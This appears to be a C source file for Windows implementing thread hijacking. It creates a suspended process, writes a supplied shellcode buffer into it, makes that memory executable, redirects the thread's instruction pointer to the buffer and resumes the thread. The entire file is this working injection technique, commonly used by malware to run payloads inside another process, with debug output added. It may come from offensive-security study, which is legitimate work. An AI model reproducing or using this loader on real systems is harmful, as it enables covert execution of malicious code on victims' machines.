#include "windows.h"
#include <stdio.h>
#include <stdint.h>

BOOL ThreadHijacking(LPWSTR lpCmdLine, LPVOID lpBuffer, SIZE_T sSize, LPVOID* outRemoteAddress)
{
    LPVOID lpRemoteAddr = NULL;
    DWORD dwOld;
    BOOL bProcessCreated = FALSE;

    STARTUPINFOW si = { 0 };
    PROCESS_INFORMATION pi = { 0 };
    si.cb = sizeof(si);

    // guarentee a defined valaue on every error
    if (outRemoteAddress) *outRemoteAddress = NULL;

    if (lpBuffer == NULL || sSize == 0) {
        printf("[!] invalid buffer or size\n");
        return FALSE;
    }

    if (!CreateProcessW(
        NULL,
        lpCmdLine,
        NULL,
        NULL,
        FALSE,
        CREATE_SUSPENDED,
        NULL,
        NULL,
        &si,
        &pi))
    {
        printf("[!] CreateProcessW failed: %lu\n", GetLastError());
        return FALSE;
    }
    printf("[+] PID: %lu  TID: %lu\n", pi.dwProcessId, pi.dwThreadId);
    bProcessCreated = TRUE; 

    // allocate remote memory using the real size
    LPVOID lpBaseAddress = VirtualAllocEx(pi.hProcess, NULL, sSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (lpBaseAddress == NULL) {
        printf("[!] VirtualAllocEx failed: %lu\n", GetLastError());
        goto _EndOfFunc;
    }
    printf("[+] VirtualAllocEx succeeded at %p\n", lpBaseAddress);
    printf("[DEBUG] Shellcode size: %zu\n", sSize);
    printf("[DEBUG] Allocated at:   %p\n", lpBaseAddress);

    // write payload to memory
    if (!WriteProcessMemory(pi.hProcess, lpBaseAddress, lpBuffer, sSize, NULL)) {
        printf("[!] WriteProcessMemory failed: %lu\n", GetLastError());
        goto _EndOfFunc;
    }

    // make executable after allocating write memory
    if (!VirtualProtectEx(pi.hProcess, lpBaseAddress, sSize,
        PAGE_EXECUTE_READWRITE, &dwOld)) {
        printf("[!] VirtualProtectEx failed: %lu\n", GetLastError());
        goto _EndOfFunc;
    }

    // define the context flag
    CONTEXT ctx = { 0 };
    ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(pi.hThread, &ctx)) {
        printf("[!] GetThreadContext failed: %lu\n", GetLastError());
        goto _EndOfFunc;
    }
    printf("[i] Original RIP: %p\n", (PVOID)ctx.Rip);

    // redirect the RIP reg to resume execution at a new memory address
    ctx.Rip = (DWORD64)(ULONG_PTR)lpBaseAddress;
    printf("[i] New RIP: %p\n", (PVOID)ctx.Rip);

    if (!SetThreadContext(pi.hThread, &ctx)) {
        printf("[!] SetThreadContext failed: %lu\n", GetLastError());
        goto _EndOfFunc;
    }
    // Debugging and tracing
    CONTEXT verifyCtx = { 0 };
    verifyCtx.ContextFlags = CONTEXT_FULL;
    GetThreadContext(pi.hThread, &verifyCtx);
    printf("[DEBUG] Verified RIP: %p\n", (PVOID)verifyCtx.Rip);
    printf("[DEBUG] Expected:     %p\n", lpBaseAddress);

    MEMORY_BASIC_INFORMATION mbi = { 0 };
    VirtualQueryEx(pi.hProcess, lpBaseAddress, &mbi, sizeof(mbi));
    printf("[DEBUG] Protect: 0x%lX (need 0x40)\n", mbi.Protect);
    printf("[DEBUG] State:   0x%lX (need 0x1000 = MEM_COMMIT)\n", mbi.State);
    printf("[DEBUG] Size:    %zu written vs %zu allocated\n", sSize, mbi.RegionSize);

    // resume thread and wait for execution to complete
    DWORD resumeResult = ResumeThread(pi.hThread);
    if (resumeResult == (DWORD)-1) { // if the function failes the return value is (DWORD) -1
        printf("[!] ResumeThread failed: %lu\n", GetLastError());
    goto _EndOfFunc;
}
    printf("[i] Previous suspend count: %lu\n", resumeResult);

    DWORD ThreadWait = WaitForSingleObject(pi.hThread, 5000);

    switch (ThreadWait) {
    case WAIT_OBJECT_0:
    {
        printf("[i] Primary thread terminated\n");

        DWORD threadCode = 0;
        DWORD processCode = 0;

        if (GetExitCodeThread(pi.hThread, &threadCode)) {
            printf("[DEBUG] Thread exit code:  0x%08lX\n",
                threadCode);
        }
        if (GetExitCodeProcess(pi.hProcess, &processCode)) {
            printf("[DEBUG] Process exit code: 0x%08lX\n",
                processCode);
        }

        break;
    }

    case WAIT_TIMEOUT:
    {
        printf("[i] Primary thread still active after 5 seconds\n");

        DWORD threadCode = 0;
        DWORD processCode = 0;

        if (GetExitCodeThread(pi.hThread, &threadCode)) {
            printf("[DEBUG] Thread status:  0x%08lX\n",
                threadCode);
        }
        if (GetExitCodeProcess(pi.hProcess, &processCode)) {
            printf("[DEBUG] Process status: 0x%08lX\n",
                processCode);
        }

        break;
    }

    case WAIT_FAILED:
        printf("[!] WaitForSingleObject failed: %lu\n",
            GetLastError());
        goto _EndOfFunc;

    default:
        printf("[!] Unexpected wait result: 0x%08lX\n",
            ThreadWait);
        goto _EndOfFunc;
    }

    // update outRemoteAddress from NULL to the base address of lpBaseAddress for debugging and tracing
    lpRemoteAddr = lpBaseAddress;
    if (outRemoteAddress) *outRemoteAddress = lpRemoteAddr;
    printf("[+] Process operation completed\n");


    // clean up
_EndOfFunc:
    if (lpRemoteAddr == NULL && lpBaseAddress != NULL)
        VirtualFreeEx(pi.hProcess, lpBaseAddress, 0, MEM_RELEASE);

    if (bProcessCreated && lpRemoteAddr == NULL) {
        // Only terminate the process if we failed
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    else if (bProcessCreated) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }

    return lpRemoteAddr != NULL;
}